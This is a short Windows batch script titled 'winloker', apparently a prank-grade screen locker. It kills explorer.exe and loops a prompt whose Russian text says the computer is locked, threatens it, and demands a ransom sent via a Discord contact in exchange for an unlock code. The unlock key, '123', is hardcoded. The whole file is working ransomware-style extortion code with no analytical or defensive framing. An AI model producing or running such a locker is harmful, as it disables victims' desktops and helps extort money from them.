@echo off
chcp 65001 >nul
set password=123
taskkill /f /IM explorer.exe
title winloker
color 04
:unlock
cls
echo Твой Комп Заблокан если што-то хоть зделаешь твоему компу хана
echo Еденственный вариант выкуп ты пишешь сюда как угодно дс:
echo там ты мне скидаваешь деньги и я скидаваю тебе код
echo                                    УДАЧИ!
echo.
set /p unlock=Plese write key to unlock:
if %unlock% == %password% (
start explorer.exe
exit
)else (
goto unlock )